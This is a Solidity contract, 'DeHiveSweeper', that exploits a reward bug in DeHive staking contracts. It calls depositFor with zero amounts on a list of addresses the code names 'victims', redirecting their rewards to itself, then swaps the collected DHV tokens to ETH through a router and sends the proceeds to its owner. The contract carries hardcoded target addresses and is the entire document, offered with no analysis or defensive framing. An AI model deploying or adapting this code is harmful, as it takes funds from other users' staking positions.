// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IStakingS {
    function depositFor(uint256 _pid, uint256 _amount, address _user) external;
}
interface IRouterS {
    function WETH() external pure returns (address);
    function swapExactTokensForETH(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint256[] memory);
}

/// @notice Batch sweeper for the DeHive StakingDHV/StakingPools depositFor(_msgSender()) reward bug.
contract DeHiveSweeper {
    IStakingS public constant STAKING_DHV = IStakingS(0x04595f9010F79422a9b411ef963e4dd1F7107704);
    IStakingS public constant STAKING_POOLS = IStakingS(0x4964B3B599B82C3FdDC56e3A9Ffd77d48c6AF0f0);
    IERC20S public constant DHV = IERC20S(0x62Dc4817588d53a056cBbD18231d91ffCcd34b2A);
    IRouterS public constant ROUTER = IRouterS(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    address payable public immutable owner;

    constructor() { owner = payable(msg.sender); }

    function sweepDHV(address[] calldata victims) public {
        for (uint256 i = 0; i < victims.length; i++) {
            STAKING_DHV.depositFor(0, 0, victims[i]);
        }
    }

    function sweepPoolsTiny(address[] calldata victims) external {
        for (uint256 i = 0; i < victims.length; i++) {
            STAKING_POOLS.depositFor(0, 0, victims[i]);
        }
    }

    function exitDHV() public {
        uint256 bal = DHV.balanceOf(address(this));
        if (bal > 0) {
            DHV.approve(address(ROUTER), bal);
            address[] memory path = new address[](2);
            path[0] = address(DHV);
            path[1] = ROUTER.WETH();
            ROUTER.swapExactTokensForETH(bal, 0, path, owner, block.timestamp);
        }
    }

    function sweepAndExit(address[] calldata victims) external {
        sweepDHV(victims);
        exitDHV();
    }

    receive() external payable {}
}
